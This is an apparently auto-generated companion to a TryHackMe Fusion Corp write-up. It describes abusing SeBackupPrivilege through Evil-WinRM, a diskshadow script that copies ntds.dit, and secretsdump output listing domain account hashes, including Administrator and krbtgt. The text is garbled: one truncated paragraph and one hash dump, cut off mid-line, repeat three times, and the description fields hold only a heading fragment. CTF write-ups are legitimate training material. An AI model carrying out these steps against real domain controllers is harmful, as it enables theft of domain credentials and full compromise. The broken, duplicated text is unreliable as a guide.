# Fusion Corp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5772A81524E409D0`
> Repository: munazzir/Tryhackme-Writeup
> Original path: Fusion-Corp.md
> Source: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Fusion-Corp.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

FUSION CORP =========== Start with nmap scan

## Concept

FUSION CORP =========== Start with nmap scan

## Objective

Reproduce the documented solution for Fusion Corp and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- User 3 (Administrator)
- User 3 (Administrator) (command 2)
- User 3 (Administrator) (command 3)

## Tools

nmap, gobuster, file, hashcat, john, impacket, evil-winrm

## Phases

### analysis: User 3 (Administrator)

jmurphy have backup privilege we can abuse this. need to download these dll on you PC 1st SeBackupPrivilegeUtils.dll, SeBackupPrivilegeCmdLets.dll 1. Create folder 2. create file name diskshadow.txt and add this 3. upload the downloaded dll files and diskshadow.txt file 4. run the diskshadow.txt file, you can download text file here. 5. Import the uploaded dll modules 6. Copy the SYSTEM file and NTDS.dit to c:\tmp and download it to your PC 7. Using Impacket-Secretdump.py get all hasher and logi

```bash
*Evil-WinRM* PS C:\> mkdir c:\tmp
```

**Expected:** └─$ secretsdump.py -system system -ntds ntds.dit LOCAL
Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation

[*] Target system bootKey: 0xeafd8ccae4277851fc8684b967747318
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: 76cf6bbf02e743fac12666e5a41342a7
[*] Reading and decrypting hashes from ntds.dit 
Administrator:500:aad3b435b51404eeaad3b435b51404ee:9653b02d945329c7270525c4c2a69c67:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
FUSION-DC$:1000:aad3b435b51404eeaad3b435b51404ee:06dad9b238c644fdc20c7633b82a72c6:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:feabe44b40ad2341cdef1fd95297ef38:::
fusion.corp\lparker:1103:aad3b435b51404eeaad3b435b51404ee:5a2ed7b4bb2cd206cc884319b97b6ce8:::
fusion.corp\jmurphy:1104:aad3b435b51404eeaad3b435b51404ee:69c62e471cf61441bb80c5af410a17a3:::
[*] Kerberos keys from ntds.dit 
Administrator:aes256-cts-hma

### analysis: User 3 (Administrator) (command 2)

jmurphy have backup privilege we can abuse this. need to download these dll on you PC 1st SeBackupPrivilegeUtils.dll, SeBackupPrivilegeCmdLets.dll 1. Create folder 2. create file name diskshadow.txt and add this 3. upload the downloaded dll files and diskshadow.txt file 4. run the diskshadow.txt file, you can download text file here. 5. Import the uploaded dll modules 6. Copy the SYSTEM file and NTDS.dit to c:\tmp and download it to your PC 7. Using Impacket-Secretdump.py get all hasher and logi

Documented artifact:
set context persistent nowriters #
set metadata c:\tmp\metadata.cab #
add volume c: alias myAlias #
create #
expose %myAlias% x: #
exec "cmd.exe" /c copy x:\windows\ntds\ntds.dit c:\tmp\ntds.dit #
delete shadows volume %myAlias% #
reset #

**Expected:** └─$ secretsdump.py -system system -ntds ntds.dit LOCAL
Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation

[*] Target system bootKey: 0xeafd8ccae4277851fc8684b967747318
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: 76cf6bbf02e743fac12666e5a41342a7
[*] Reading and decrypting hashes from ntds.dit 
Administrator:500:aad3b435b51404eeaad3b435b51404ee:9653b02d945329c7270525c4c2a69c67:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
FUSION-DC$:1000:aad3b435b51404eeaad3b435b51404ee:06dad9b238c644fdc20c7633b82a72c6:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:feabe44b40ad2341cdef1fd95297ef38:::
fusion.corp\lparker:1103:aad3b435b51404eeaad3b435b51404ee:5a2ed7b4bb2cd206cc884319b97b6ce8:::
fusion.corp\jmurphy:1104:aad3b435b51404eeaad3b435b51404ee:69c62e471cf61441bb80c5af410a17a3:::
[*] Kerberos keys from ntds.dit 
Administrator:aes256-cts-hma

### analysis: User 3 (Administrator) (command 3)

jmurphy have backup privilege we can abuse this. need to download these dll on you PC 1st SeBackupPrivilegeUtils.dll, SeBackupPrivilegeCmdLets.dll 1. Create folder 2. create file name diskshadow.txt and add this 3. upload the downloaded dll files and diskshadow.txt file 4. run the diskshadow.txt file, you can download text file here. 5. Import the uploaded dll modules 6. Copy the SYSTEM file and NTDS.dit to c:\tmp and download it to your PC 7. Using Impacket-Secretdump.py get all hasher and logi

```bash
*Evil-WinRM* PS C:\tmp> upload SeBackupPrivilegeCmdLets.dll

*Evil-WinRM* PS C:\tmp> upload SeBackupPrivilegeUtils.dll

*Evil-WinRM* PS C:\tmp> upload diskshadow.txt
```

**Expected:** └─$ secretsdump.py -system system -ntds ntds.dit LOCAL
Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation

[*] Target system bootKey: 0xeafd8ccae4277851fc8684b967747318
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: 76cf6bbf02e743fac12666e5a41342a7
[*] Reading and decrypting hashes from ntds.dit 
Administrator:500:aad3b435b51404eeaad3b435b51404ee:9653b02d945329c7270525c4c2a69c67:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
FUSION-DC$:1000:aad3b435b51404eeaad3b435b51404ee:06dad9b238c644fdc20c7633b82a72c6:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:feabe44b40ad2341cdef1fd95297ef38:::
fusion.corp\lparker:1103:aad3b435b51404eeaad3b435b51404ee:5a2ed7b4bb2cd206cc884319b97b6ce8:::
fusion.corp\jmurphy:1104:aad3b435b51404eeaad3b435b51404ee:69c62e471cf61441bb80c5af410a17a3:::
[*] Kerberos keys from ntds.dit 
Administrator:aes256-cts-hma

## Source

- Repository: `munazzir/Tryhackme-Writeup`
- Path: `Fusion-Corp.md`
- Commit: `f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e`
- URL: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Fusion-Corp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
